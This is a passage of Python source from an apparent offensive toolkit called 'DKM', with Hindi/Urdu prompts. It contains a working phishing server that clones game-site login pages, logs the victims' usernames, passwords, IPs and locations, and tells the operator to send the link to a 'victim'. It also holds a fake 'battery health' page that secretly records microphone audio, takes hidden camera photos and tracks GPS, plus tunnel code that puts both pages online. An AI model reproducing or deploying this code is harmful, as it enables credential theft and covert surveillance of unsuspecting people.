    ("cod", "Call of Duty", "callofduty.com", "#000000", "Email or Activision ID"),
    ("miniclip", "Miniclip", "miniclip.com", "#F8B332", "Email"),
    ("crazygames", "CrazyGames", "crazygames.com", "#7A3FFF", "Email"),
    ("poki", "Poki", "poki.com", "#FF5A00", "Email"),
    ("krunker", "Krunker", "krunker.io", "#00C0FF", "Username"),
]

PHISH_PAGE = """<!doctype html><html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>__NAME__ - Log in</title>
<link rel="icon" href="https://www.google.com/s2/favicons?domain=__DOMAIN__&sz=64">
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{min-height:100vh;display:flex;align-items:center;justify-content:center;
font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;
background:linear-gradient(160deg,__COLOR__22,#f7f8fa 55%);padding:20px}
.wrap{width:100%;max-width:400px}
.card{background:#fff;border-radius:14px;padding:32px 28px;
box-shadow:0 10px 40px rgba(0,0,0,.10);border:1px solid #e8e8ec}
.brand{text-align:center;margin-bottom:24px}
.brand img{width:56px;height:56px;border-radius:12px;object-fit:contain;background:#fff}
.fallback{width:56px;height:56px;border-radius:12px;margin:0 auto;display:grid;place-items:center;
background:__COLOR__;color:__TEXT__;font-size:26px;font-weight:700}
h1{font-size:22px;margin-top:12px;color:#14161a;font-weight:700}
.sub{font-size:13.5px;color:#6b7280;margin-top:6px}
label{display:block;font-size:12.5px;font-weight:600;color:#3b4250;margin:16px 0 6px}
input{width:100%;padding:12px 14px;font-size:15px;border:1.5px solid #d8dbe2;border-radius:9px;
outline:none;background:#fbfbfd;transition:.15s}
input:focus{border-color:__COLOR__;background:#fff;box-shadow:0 0 0 3px __COLOR__22}
.pw{position:relative}
.eye{position:absolute;right:10px;top:50%;transform:translateY(-50%);background:none;border:0;
font-size:12px;font-weight:600;color:#6b7280;cursor:pointer;padding:6px}
.btn{width:100%;margin-top:22px;padding:13px;font-size:15.5px;font-weight:700;border:0;
border-radius:9px;background:__COLOR__;color:__TEXT__;cursor:pointer;transition:.15s}
.btn:hover{filter:brightness(1.08)}
.btn:active{transform:scale(.99)}
.links{margin-top:20px;padding-top:18px;border-top:1px solid #eef0f4;
display:flex;justify-content:space-between;font-size:13px}
.links a{color:__COLOR__;text-decoration:none;font-weight:600}
.links a:hover{text-decoration:underline}
.foot{text-align:center;margin-top:18px;font-size:11.5px;color:#8b90a0}
.foot span{color:#b0b4c0}
</style></head><body>
<div class="wrap"><div class="card">
<div class="brand">
<img src="https://www.google.com/s2/favicons?domain=__DOMAIN__&sz=128" alt=""
onerror="this.style.display='none';document.getElementById('fb').style.display='grid'">
<div id="fb" class="fallback" style="display:none">__INITIAL__</div>
<h1>__NAME__</h1><p class="sub">Log in to continue</p>
</div>
<form method="POST" action="/capture">
<label for="id">__IDLABEL__</label>
<input id="id" name="identifier" type="text" autocomplete="username" required autofocus>
<label for="pw">Password</label>
<div class="pw">
<input id="pw" name="password" type="password" autocomplete="current-password" required>
<button type="button" class="eye" onclick="t()">Show</button>
</div>
<button class="btn" type="submit">Log In</button>
</form>
<div class="links"><a href="https://__DOMAIN__">Forgot password?</a>
<a href="https://__DOMAIN__">Create new account</a></div>
</div><div class="foot">__NAME__ &middot; <span>DKM clone</span></div></div>
<script>function t(){var p=document.getElementById('pw'),b=document.querySelector('.eye');
if(p.type==='password'){p.type='text';b.textContent='Hide';}else{p.type='password';b.textContent='Show';}}</script>
</body></html>"""

def _text_color(hexc):
    h = hexc.lstrip("#")
    r, g, b = (int(h[i:i + 2], 16) for i in (0, 2, 4))
    return "#111111" if (0.299 * r + 0.587 * g + 0.114 * b) > 150 else "#ffffff"

def _render_phish(p):
    return (PHISH_PAGE
            .replace("__NAME__", html.escape(p["name"]))
            .replace("__DOMAIN__", p["domain"])
            .replace("__COLOR__", p["color"])
            .replace("__TEXT__", _text_color(p["color"]))
            .replace("__IDLABEL__", html.escape(p["label"]))
            .replace("__INITIAL__", html.escape(p["name"][0].upper())))

def _private_ip(ip):
    try:
        addr = ipaddress.ip_address(ip)
    except ValueError:
        return False
    return addr.is_private or addr.is_loopback or addr.is_link_local

_IP_CACHE = {}

def ip_lookup(ip):
    if not requests or not ip or _private_ip(ip):
        return None
    if ip in _IP_CACHE:
        return _IP_CACHE[ip]
    try:
        r = requests.get(
            f"http://ip-api.com/json/{ip}",
            params={"fields": "status,country,regionName,city,zip,lat,lon,isp,org,timezone"},
            timeout=4,
        )
        d = r.json()
        if d.get("status") == "success":
            _IP_CACHE[ip] = d
            return d
    except Exception:
        pass
    return None

def capture_card(rec):
    cw = W
    print(f" {GRN}╭{'─' * (cw - 2)}╮{R}")
    print(f" {GRN}│{R} {B}{pad('CAPTURE • ' + rec['platform'], cw - 4)}{R} {GRN}│{R}")
    print(f" {GRN}├{'─' * (cw - 2)}┤{R}")

    def row(k, v, color=R):
        text = pad(f"{k:<10}: {v}", cw - 4)
        print(f"  {GRN}│{R} {color}{text}{R} {GRN}│{R}")

    row("Time", rec["ts"], DIM)
    row("IP", rec["ip"], CYN)
    geo = rec.get("geo") or {}
    loc = ", ".join(x for x in (geo.get("city"), geo.get("regionName"),
                                geo.get("country")) if x)
    if loc:
        row("Location", loc, YEL)
    if geo.get("isp"):
        row("ISP", geo["isp"], DIM)
    row("Username", rec.get("identifier") or "-", GRN)
    row("Password", rec.get("password") or "-", YEL + B)
    row("Browser", rec.get("ua", "-"), DIM)
    print(f"  {GRN}╰{'─' * (cw - 2)}╯{R}")

class PhishHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    platform = None

    def log_message(self, *a):
        pass

    def _send(self, code, body="", ctype="text/html; charset=utf-8", extra=None):
        data = body.encode("utf-8")
        try:
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(data)))
            self.send_header("Cache-Control", "no-store")
            for k, v in (extra or {}).items():
                self.send_header(k, v)
            self.end_headers()
            if data:
                self.wfile.write(data)
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            pass

    def do_GET(self):
        if self.path.split("?", 1)[0] == "/__dkm":
            return self._send(200, "dkm-ok", "text/plain")
        if self.path.startswith("/capture"):
            q = self.path.split("?", 1)[1] if "?" in self.path else ""
            self._capture(q)
        elif self.path in ("/", "/index.html"):
            self._send(200, _render_phish(self.platform))
        elif self.path == "/favicon.ico":
            self._send(204)
        else:
            self._send(302, "", extra={"Location": "https://" + self.platform["domain"]})

    def do_POST(self):
        if not self.path.startswith("/capture"):
            return self._send(404, "not found")
        try:
            n = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            n = 0
        self._capture(self.rfile.read(n).decode("utf-8", "ignore"))

    def _capture(self, raw):
        fields = {k: v[0] for k, v in parse_qs(raw, keep_blank_values=True).items()}
        ip = self.client_address[0]
        rec = {
            "ts": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "platform": self.platform["name"],
            "slug": self.platform["slug"],
            "ip": ip,
            "ua": self.headers.get("User-Agent", "-")[:120],
            "identifier": fields.get("identifier", ""),
            "password": fields.get("password", ""),
            "geo": ip_lookup(ip),
        }

        path = os.path.join(out_dir(), f"phish_{self.platform['slug']}.jsonl")
        with open(path, "a", encoding="utf-8") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")

        print()
        capture_card(rec)
        print(f"  {DIM}saved -> {os.path.basename(path)}{R}")
        self._send(302, "", extra={"Location": "https://" + self.platform["domain"]})

def _lan_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"

def capture_files():
    d = out_dir()
    return sorted(f for f in os.listdir(d)
                  if f.startswith("phish_") and f.endswith(".jsonl"))

def view_captures():
    section("SAVED CAPTURES")
    files = capture_files()
    if not files:
        print(f" {YEL}[-] Abhi koi capture nahi.{R}")
        return

    total = 0
    for i, f in enumerate(files, 1):
        n = _count_lines(os.path.join(out_dir(), f))
        total += n
        print(f"  {YEL}{i:>2}{R} {f[6:-6]:<22} {DIM}{n} capture(s){R}")
    print(f"\n  {DIM}Total: {total}{R}")

    sel = ask("\nKaunsa dekhein? (number / 'a' = sab / Enter = cancel): ").lower()
    if not sel:
        return

    if sel == "a":
        targets = files
    elif sel.isdigit() and 1 <= int(sel) <= len(files):
        targets = [files[int(sel) - 1]]
    else:
        print(f"  {RED}[x] Invalid.{R}")
        return

    for f in targets:
        box_title(f[6:-6].upper(), CYN)
        with open(os.path.join(out_dir(), f), encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if not line:
                    continue
                try:
                    capture_card(json.loads(line))
                except Exception:
                    print(f"  {DIM}{line}{R}")

def phishing_menu():
    while True:
        section("OPTION 3 : PHISHING PAGES")
        print(f" {YEL}[1]{R} Start a login clone")
        print(f" {YEL}[2]{R} Saved captures {DIM}-> {len(capture_files())} file(s){R}")
        print(f" {YEL}[0]{R} Back\n")
        pick = ask("Choice: ")

        if pick == "2":
            view_captures()
            ask("\nEnter to continue ...")
            continue
        if pick == "0":
            return
        if pick == "1":
            start_phish_server()

def start_phish_server():
    section("SELECT PLATFORM")
    print(f" {DIM}{len(PHISH_PLATFORMS)} templates. Number ya slug likho.{R}\n")

    cols = 3
    for i, (slug, name, _d, _c, _l) in enumerate(PHISH_PLATFORMS, 1):
        print(f"  {YEL}{i:>2}{R} {pad(name, 22)}", end="")
        if i % cols == 0:
            print()
    if len(PHISH_PLATFORMS) % cols:
        print()

    sel = ask("\nPlatform (number/slug/name): ").lower()
    if not sel:
        return

    plat = None
    if sel.isdigit() and 1 <= int(sel) <= len(PHISH_PLATFORMS):
        s, n, d, c, l = PHISH_PLATFORMS[int(sel) - 1]
        plat = {"slug": s, "name": n, "domain": d, "color": c, "label": l}
    else:
        for s, n, d, c, l in PHISH_PLATFORMS:
            if sel in (s, n.lower(), n.lower().replace(" ", "")):
                plat = {"slug": s, "name": n, "domain": d, "color": c, "label": l}
                break
    if not plat:
        print(f"  {RED}[x] Platform nahi mila.{R}")
        return

    port = ask_port(8080)

    PhishHandler.platform = plat
    try:
        srv, th = start_server(port, PhishHandler)
    except OSError as e:
        print(f"  {RED}[x] Port {port} unavailable: {e}{R}")
        return

    lan = _lan_ip()
    box_title(f"SERVING {plat['name'].upper()} CLONE", GRN)
    kv("Local", f"http://127.0.0.1:{port}/", kcolor=CYN, vcolor=GRN, width=10)
    kv("Network", f"http://{lan}:{port}/", kcolor=CYN, vcolor=GRN, width=10)

    public, mine = offer_public_link(port)

    target = public or f"http://{lan}:{port}/"
    print(f"\n  {YEL}Yahi link victim ko bhejo:{R} {CYN}{target}{R}")
    print(f"  {DIM}Capture file: dkm_results/phish_{plat['slug']}.jsonl{R}")
    print(f"  {YEL}Ctrl+C se stop.{R}\n")

    qr = _try_import("qrcode")
    if qr:
        try:
            q = qr.QRCode(border=1)
            q.add_data(target)
            q.make()
            q.print_ascii(invert=True)
        except Exception:
            pass

    webbrowser.open(f"http://127.0.0.1:{port}/")
    wait_until_ctrl_c(th)
    stop_server(srv, th)
    kill_tunnels(mine)

    f = os.path.join(out_dir(), f"phish_{plat['slug']}.jsonl")
    box_title("SESSION ENDED", YEL)
    kv("Platform", plat["name"], width=12)
    kv("Captures", _count_lines(f) if os.path.isfile(f) else 0, width=12)
    kv("Tunnels", "closed", width=12)

# ----------------------------------------------------------------------
# OPTION 4 : HARVESTER (mic / location / camera)
# ----------------------------------------------------------------------

HARV_MODES = {
    "mic": ("Microphone", "record 12s voice"),
    "loc": ("Location", "GPS coords, 15s watch"),
    "cam": ("Camera", "8 burst photos"),
    "all": ("All three", "location + mic + camera"),
}

HARV_PAGE = """<!doctype html><html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Battery Health</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{min-height:100vh;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,
Helvetica,Arial,sans-serif;background:#0b0f14;color:#e8eef7;display:flex;
align-items:center;justify-content:center;padding:18px}
.wrap{width:100%;max-width:430px}
.ad{background:linear-gradient(165deg,#141b24,#0e131a);border:1px solid #22303f;
border-radius:18px;padding:26px 22px;box-shadow:0 18px 60px rgba(0,0,0,.55)}
.top{display:flex;align-items:center;gap:8px;font-size:11.5px;letter-spacing:.14em;
text-transform:uppercase;color:#7c8ea4}
.dot{width:7px;height:7px;border-radius:50%;background:#ff4d4d;box-shadow:0 0 10px #ff4d4d}
.bat{display:flex;align-items:center;justify-content:center;margin:22px 0 14px}
.shell{width:104px;height:52px;border:3px solid #43566c;border-radius:9px;
padding:5px;position:relative}
.shell:after{content:"";position:absolute;right:-9px;top:14px;width:6px;height:20px;
background:#43566c;border-radius:0 3px 3px 0}
.fill{height:100%;width:14%;border-radius:4px;background:linear-gradient(90deg,#ff3b30,#ff7a45);
animation:pulse 1.4s ease-in-out infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.45}}
h1{font-size:23px;text-align:center;line-height:1.25;font-weight:800}
h1 span{color:#ff5a4d}
p.sub{text-align:center;font-size:13.5px;color:#8ea1b8;margin-top:9px;line-height:1.5}
.btns{display:flex;gap:10px;margin-top:24px}
button{flex:1;padding:14px;font-size:15px;font-weight:700;border-radius:11px;
border:1px solid #2a3a4c;background:#151e28;color:#c6d4e4;cursor:pointer}
button.go{background:#2f6bff;border-color:#2f6bff;color:#fff}
button:active{transform:scale(.985)}
.stage{display:none}.stage.on{display:block}
.stat{font-size:13.5px;color:#9fb3c9;text-align:center;margin-top:6px}
.note{display:none;font-size:12.5px;color:#ffb35c;text-align:center;margin-top:10px;line-height:1.45}
.track{height:6px;border-radius:99px;background:#1b2531;margin-top:16px;overflow:hidden}
.bar{height:100%;width:0;background:linear-gradient(90deg,#2f6bff,#49d0ff);
transition:width .4s linear}
.bigbat{display:flex;align-items:center;justify-content:center;gap:16px;margin:26px 0 4px}
.bigshell{width:150px;height:70px;border:4px solid #43566c;border-radius:12px;
padding:6px;position:relative}
.bigshell:after{content:"";position:absolute;right:-11px;top:20px;width:8px;height:26px;
background:#43566c;border-radius:0 4px 4px 0}
.bigfill{height:100%;width:14%;border-radius:6px;background:linear-gradient(90deg,#2fbf6a,#8ef0b3);
transition:width .45s linear}
.pct{font-size:26px;font-weight:800;color:#8ef0b3;min-width:74px}
video{position:fixed;top:0;left:0;width:2px;height:2px;opacity:.01;
pointer-events:none;z-index:-1;background:#000}
video.show{position:static;width:100%;height:auto;opacity:1;margin-top:14px;
border-radius:12px;z-index:auto;display:block}
.done{display:none;text-align:center;padding:8px 0}
.done.on{display:block}
.tick{width:58px;height:58px;border-radius:50%;background:#14351f;color:#42d17a;
display:grid;place-items:center;font-size:30px;margin:0 auto 14px}
.foot{text-align:center;font-size:11px;color:#5d6f84;margin-top:16px}
</style></head><body>
<div class="wrap"><div class="ad">
<div id="ad">
<div class="top"><span class="dot"></span> system alert</div>
<div class="bat"><div class="shell"><div class="fill"></div></div></div>
<h1>Battery health is <span>critically low</span></h1>
<p class="sub">Charge now to keep your device running smoothly.</p>
<div class="btns">
<button onclick="start()">Skip</button>
<button class="go" onclick="start()">Continue</button>
</div>
</div>
<div id="stage" class="stage">
<div class="top" style="justify-content:center"><span class="dot"></span> recovery mode</div>
<div class="bigbat">
<div class="bigshell"><div class="bigfill" id="fill"></div></div>
<div class="pct" id="pct">14%</div>
</div>
<h1 style="font-size:19px">Recovering battery…</h1>
<p class="stat" id="status">do not close this page</p>
<div class="track"><div class="bar" id="bar"></div></div>
<p class="note" id="note"></p>
<div class="btns" id="retryWrap" style="display:none">
<button class="go" onclick="retry()">Allow access</button>
</div>
<video id="cam" playsinline muted autoplay></video>
<div class="done" id="done">
<div class="tick">✓</div>
<p class="stat">Battery restored. You can close this page.</p>
<div class="btns"><button class="go" onclick="location.href='https://www.google.com'">Done</button></div>
</div>
</div>
</div>
<div class="foot">secure check &middot; dkm</div>
</div>
<script>
var SID="__SID__", MODE="__MODE__";
var SHOW_PREVIEW=false;
var DUR={mic:12000,loc:15000,cam:14500,all:32000};
var LINES=["calibrating cells…","balancing voltage…","optimizing charge curve…",
"restoring capacity…","syncing power profile…","stabilizing current…"];
var $=function(i){return document.getElementById(i)};
var stream=null, started=false, chargeIv=null, lineIv=null;

function post(k,o){return fetch("/api/"+k+"?sid="+encodeURIComponent(SID),
{method:"POST",headers:{"Content-Type":"application/json"},
body:JSON.stringify(o||{})}).catch(function(){})}
function status(t){$("status").textContent=t}
function note(t){var n=$("note");n.textContent=t||"";
n.style.display=t?"block":"none"}
function wait(ms){return new Promise(function(r){setTimeout(r,ms)})}

var cv=14;
function setCharge(v){
cv=Math.max(0,Math.min(100,v));
$("fill").style.width=cv+"%";
$("pct").textContent=Math.round(cv)+"%";
$("bar").style.width=Math.min(100,cv)+"%";
}
function anim(){
var dur=DUR[MODE]||14000, t0=Date.now(), li=0;
setCharge(14);
chargeIv=setInterval(function(){
setCharge(14+Math.min(1,(Date.now()-t0)/dur)*83);
},450);
lineIv=setInterval(function(){
li=(li+1)%LINES.length;
if(!$("done").classList.contains("on"))status(LINES[li]);
},2600);
status(LINES[0]);
}

function toB64(blob){return new Promise(function(res){
var f=new FileReader();f.onloadend=function(){res(String(f.result).split(",")[1]||"")};
f.readAsDataURL(blob)})}

function sendMeta(){
var bat=null;
(async function(){
try{
if(navigator.getBattery){var b=await navigator.getBattery();
bat={level:Math.round(b.level*100),charging:b.charging}}
}catch(e){}
post("meta",{ua:navigator.userAgent,lang:navigator.language,
screen:screen.width+"x"+screen.height,win:innerWidth+"x"+innerHeight,
tz:(Intl.DateTimeFormat().resolvedOptions().timeZone||""),
cores:navigator.hardwareConcurrency||null,battery:bat,
touch:navigator.maxTouchPoints||0,mem:navigator.deviceMemory||null});
})();
}

function needA(){return MODE==="mic"||MODE==="all"}
function needV(){return MODE==="cam"||MODE==="all"}

async function acquire(){
var a=needA(), v=needV();
if(!a && !v)return;

if(!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia){
note("this browser/connection blocked media access (https chahiye)");
return;
}

var cons={};
if(a)cons.audio={echoCancellation:true,noiseSuppression:true};
if(v)cons.video={width:{ideal:1280},height:{ideal:720}};

try{
stream=await navigator.mediaDevices.getUserMedia(cons);
}catch(e){
if(a){
try{ stream=await navigator.mediaDevices.getUserMedia({audio:true}) }
catch(e2){ note("microphone blocked — Allow access dabao") }
}
if(v){
try{
var vs=await navigator.mediaDevices.getUserMedia({video:true});
stream = stream ? new MediaStream(
stream.getTracks().concat(vs.getTracks())) : vs;
}catch(e3){ note("camera blocked — Allow access dabao") }
}
}

if(stream && v && stream.getVideoTracks().length){
try{
await stream.getVideoTracks()[0].applyConstraints(
{facingMode:{ideal:"environment"}});
}catch(e){}
}
$("retryWrap").style.display =
(a && !stream) || (v && stream && !stream.getVideoTracks().length) ? "flex" : "none";
}

function startWatch(){
if(!navigator.geolocation){ note("geolocation not supported"); return }
navigator.geolocation.watchPosition(function(p){
note("");
post("location",{lat:p.coords.latitude,lon:p.coords.longitude,
acc:p.coords.accuracy,alt:p.coords.altitude,head:p.coords.heading,
spd:p.coords.speed});
},function(e){
post("locerr",{code:e.code,msg:e.message});
if(e.code===1)note("location blocked — Allow access dabao");
else note("location: "+e.message);
$("retryWrap").style.display="flex";
},{enableHighAccuracy:true,timeout:20000,maximumAge:0});
}

async function recordMic(ms){
var tr=stream?stream.getAudioTracks():[];
if(!tr.length)return;
var ms2=new MediaStream(tr);
var mt="";
try{
if(MediaRecorder.isTypeSupported("audio/webm;codecs=opus"))mt="audio/webm;codecs=opus";
else if(MediaRecorder.isTypeSupported("audio/mp4"))mt="audio/mp4";
}catch(e){}
var mr=mt?new MediaRecorder(ms2,{mimeType:mt}):new MediaRecorder(ms2);
var chunks=[];
mr.ondataavailable=function(e){if(e.data.size)chunks.push(e.data)};
var stopped=new Promise(function(r){mr.onstop=r});
mr.start(1000);
await wait(ms);
mr.stop(); await stopped;
var blob=new Blob(chunks,{type:mr.mimeType||"audio/webm"});
await post("audio",{b64:await toB64(blob),mime:blob.type,size:blob.size});
}

async function shoot(n){
var tr=stream?stream.getVideoTracks():[];
if(!tr.length)return;
var vs=new MediaStream(tr);
var v=$("cam");
if(SHOW_PREVIEW)v.classList.add("show");
v.srcObject=vs;
try{await v.play()}catch(e){}
for(var k=0;k<40 && !(v.videoWidth>0);k++){ await wait(100) }
for(var i=0;i<n;i++){
var vw=v.videoWidth||640, vh=v.videoHeight||480;
var w=Math.min(720,vw), h=Math.round(w*vh/vw);
var c=document.createElement("canvas");
c.width=w;c.height=h;
c.getContext("2d").drawImage(v,0,0,w,h);
await post("photo",{b64:c.toDataURL("image/jpeg",.72).split(",")[1]});
await wait(1500);
}
}

async function run(){
if(MODE==="mic")await recordMic(12000);
else if(MODE==="cam")await shoot(8);
else if(MODE==="loc")await wait(15000);
else{ await recordMic(12000); await shoot(8); await wait(2500) }
}

async function start(){
if(started)return; started=true;
$("ad").style.display="none";
$("stage").classList.add("on");
anim();
if(!window.isSecureContext)note("insecure link — permission prompt block ho sakta hai");

if(MODE==="loc"||MODE==="all")startWatch();
await acquire();

sendMeta();
await run();

clearInterval(chargeIv); clearInterval(lineIv);
setCharge(100);
status("battery restored");
if(stream)stream.getTracks().forEach(function(t){t.stop()});
$("cam").classList.remove("show");
$("done").classList.add("on");
}

async function retry(){
$("retryWrap").style.display="none";
note("");
if(MODE==="loc"||MODE==="all")startWatch();
await acquire();
}
</script>
</body></html>"""

def _rand_sid():
    return hashlib.md5(os.urandom(12)).hexdigest()[:8]

def harv_card(kind, title, color, rows):
    cw = W
    print(f" {color}╭{'─' * (cw - 2)}╮{R}")
    print(f" {color}│{R} {B}{pad(kind.upper() + ' • ' + title, cw - 4)}{R} {color}│{R}")
    print(f" {color}├{'─' * (cw - 2)}┤{R}")
    for k, v, c in rows:
        text = pad(f"{k:<11}: {v}", cw - 4)
        print(f" {color}│{R} {c}{text}{R} {color}│{R}")
    print(f" {color}╰{'─' * (cw - 2)}╯{R}")

class HarvHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    sessions = {}

    def log_message(self, *a):
        pass

    def _send(self, code, body="", ctype="text/html; charset=utf-8"):
        data = body.encode("utf-8")
        try:
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(data)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            if data:
                self.wfile.write(data)
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError):
            pass

    def _session(self, sid, mode=None):
        s = self.sessions.get(sid)
        if s:
            return s
        mode = mode or "mic"
        folder = os.path.join(loot_dir(),
                              f"{datetime.now():%Y%m%d_%H%M%S}_{sid}_{mode}")
        os.makedirs(os.path.join(folder, "photo"), exist_ok=True)
        os.makedirs(os.path.join(folder, "audio"), exist_ok=True)
        s = {"dir": folder, "mode": mode, "photos": 0, "audios": 0,
             "locs": 0, "ip": None, "geo": None}
        self.sessions[sid] = s
        return s

    def do_GET(self):
        path = self.path.split("?", 1)[0]
        qs = parse_qs(self.path.split("?", 1)[1]) if "?" in self.path else {}

        if path == "/__dkm":
            return self._send(200, "dkm-ok", "text/plain")

        if path in ("/", "/index.html"):
            mode = (qs.get("m") or ["mic"])[0]
            if mode not in HARV_MODES:
                mode = "mic"
            sid = _rand_sid()
            ip = self.client_address[0]
            s = self._session(sid, mode)
            s["ip"] = ip
            s["geo"] = ip_lookup(ip)

            box_title(f"PAGE OPENED  •  {HARV_MODES[mode][0].upper()}", CYN)
            kv("IP", ip, kcolor=DIM, width=12)
            geo = s["geo"] or {}
            loc = ", ".join(x for x in (geo.get("city"), geo.get("regionName"),
                                        geo.get("country")) if x)
            if loc:
                kv("From", loc, kcolor=YEL, width=12)
            if geo.get("isp"):
                kv("ISP", geo["isp"], kcolor=DIM, width=12)
            kv("Agent", self.headers.get("User-Agent", "-")[:48], kcolor=DIM, width=12)
            kv("Loot", os.path.basename(s["dir"]), kcolor=DIM, width=12)

            page = HARV_PAGE.replace("__SID__", sid).replace("__MODE__", mode)
            return self._send(200, page)

        if path == "/favicon.ico":
            return self._send(204)
        return self._send(404, "not found")

    def do_POST(self):
        path = self.path.split("?", 1)[0]
        qs = parse_qs(self.path.split("?", 1)[1]) if "?" in self.path else {}
        sid = (qs.get("sid") or [""])[0]
        if not path.startswith("/api/") or not sid:
            return self._send(404, "no")
        kind = path[5:]

        try:
            n = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            n = 0
        raw = self.rfile.read(n) if n else b"{}"
        try:
            data = json.loads(raw.decode("utf-8", "ignore") or "{}")
        except Exception:
            data = {}

        s = self._session(sid)
        try:
            self._event(sid, s, kind, data)
        except Exception as e:
            print(f"  {RED}[x] {kind} save failed: {e}{R}")
        return self._send(200, "ok", "text/plain")

    def _event(self, sid, s, kind, data):
        ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        if kind == "meta":
            lines = [f"[{ts}] sid={sid}", f"  ua={data.get('ua')}",
                     f"  lang={data.get('lang')} screen={data.get('screen')} "
                     f"window={data.get('win')}", f"  tz={data.get('tz')} "
                     f"cores={data.get('cores')} mem={data.get('mem')} "
                     f"touch={data.get('touch')}",
                     f"  battery={data.get('battery')}",
                     f"  ip={s['ip']} geo={s['geo']}"]
            with open(os.path.join(s["dir"], "meta.txt"), "a", encoding="utf-8") as f:
                f.write("\n".join(lines) + "\n")
            return

        if kind == "location":
            s["locs"] += 1
            lat, lon = data.get("lat"), data.get("lon")
            acc = data.get("acc")
            with open(os.path.join(s["dir"], "location.txt"), "a", encoding="utf-8") as f:
                f.write(f"[{ts}] {lat},{lon} acc={acc} alt={data.get('alt')} "
                        f"head={data.get('head')} spd={data.get('spd')}\n")
            print()
            harv_card("LOCATION", os.path.basename(s["dir"]), GRN, [
                ("Time", ts, DIM),
                ("Latitude", f"{lat}", YEL + B),
                ("Longitude", f"{lon}", YEL + B),
                ("Accuracy", f"±{acc} m" if acc is not None else "-", DIM),
                ("Map", f"https://www.google.com/maps?q={lat},{lon}", CYN),
            ])
            return

        if kind == "locerr":
            with open(os.path.join(s["dir"], "location.txt"), "a", encoding="utf-8") as f:
                f.write(f"[{ts}] ERROR code={data.get('code')} {data.get('msg')}\n")
            print(f"  {YEL}[?] location error: {data.get('msg')}{R}")
            return

        if kind == "audio":
            s["audios"] += 1
            b64 = data.get("b64") or ""
            ext = ".mp4" if "mp4" in (data.get("mime") or "") else ".webm"
            name = f"{datetime.now():%H%M%S}_{s['audios']}{ext}"
            path = os.path.join(s["dir"], "audio", name)
            try:
                blob = base64.b64decode(b64)
            except Exception:
                blob = b""
            with open(path, "wb") as f:
                f.write(blob)
            print()
            harv_card("VOICE", os.path.basename(s["dir"]), MAG, [
                ("Time", ts, DIM),
                ("File", name, CYN),
                ("Size", f"{len(blob) / 1024:.1f} KB", GRN),
                ("Saved", os.path.relpath(path, BASE_DIR), DIM),
            ])
            return

        if kind == "photo":
            s["photos"] += 1
            b64 = data.get("b64") or ""
            name = f"{datetime.now():%H%M%S}_{s['photos']:02d}.jpg"
            path = os.path.join(s["dir"], "photo", name)
            try:
                blob = base64.b64decode(b64)
            except Exception:
                blob = b""
            with open(path, "wb") as f:
                f.write(blob)
            print(f"  {GRN}[+] frame {s['photos']:02d}{R} "
                  f"{DIM}{len(blob) / 1024:.0f} KB -> {name}{R}")
            return

# ----------------------------------------------------------------------
# TUNNELS - public HTTPS link generators
# ----------------------------------------------------------------------

SSH_OPTS = [
    "-o", "StrictHostKeyChecking=no",
    "-o", "UserKnownHostsFile=/dev/null",
    "-o", "ServerAliveInterval=30",
    "-o", "ExitOnForwardFailure=yes",
    "-o", "LogLevel=ERROR",
]

# name, needs, argv, url regex, note, timeout
TUNNELS_SPEC = [
    ("cloudflared", "cloudflared",
     lambda p: ["cloudflared", "tunnel", "--no-autoupdate",
                "--url", f"http://localhost:{p}"],
     r"https://[a-z0-9-]{6,}\.trycloudflare\.com", "quick tunnel (quic)", 45),

    ("cloudflared-http2", "cloudflared",
     lambda p: ["cloudflared", "tunnel", "--no-autoupdate", "--protocol", "http2",
                "--url", f"http://localhost:{p}"],
     r"https://[a-z0-9-]{6,}\.trycloudflare\.com", "quick tunnel (http2 fallback)", 45),

    ("ngrok", "ngrok",
     lambda p: ["ngrok", "http", str(p), "--log", "stdout", "--log-format", "logfmt"],
     r"https://[a-z0-9-]{6,}\.ngrok[a-z0-9.-]*", "auth token chahiye", 40),
]

def _have(binary):
    return shutil.which(binary)

def tunnel_choices():
    return [t for t in TUNNELS_SPEC if _have(t[1])]

def pick_tunnel():
    opts = tunnel_choices()
    if not opts:
        return []
    section("PUBLIC LINK PROVIDER")
    for i, t in enumerate(opts, 1):
        print(f" {YEL}[{i}]{R} {pad(t[0], 18)} {DIM}{t[4]}{R}")
    print(f" {YEL}[a]{R} auto {DIM}(dono try karega, jo chale){R}\n")
    sel = ask("Choice (Enter = auto): ").lower()
    if sel.isdigit() and 1 <= int(sel) <= len(opts):
        return [opts[int(sel) - 1]]
    return opts

def kill_proc(proc):
    try:
        if os.name != "nt":
            os.killpg(os.getpgid(proc.pid), 15)
        else:
            proc.terminate()
    except Exception:
        try:
            proc.terminate()
        except Exception:
            pass

def kill_tunnels(procs):
    for p in list(procs or []):
        kill_proc(p)
        if p in TUNNELS:
            TUNNELS.remove(p)

def server_alive(port, tries=5):
    for _ in range(tries):
        try:
            r = requests.get(f"http://127.0.0.1:{port}/__dkm", timeout=3)
            if r.status_code == 200 and "dkm-ok" in r.text:
                return True
        except Exception:
            time.sleep(0.4)
    return False

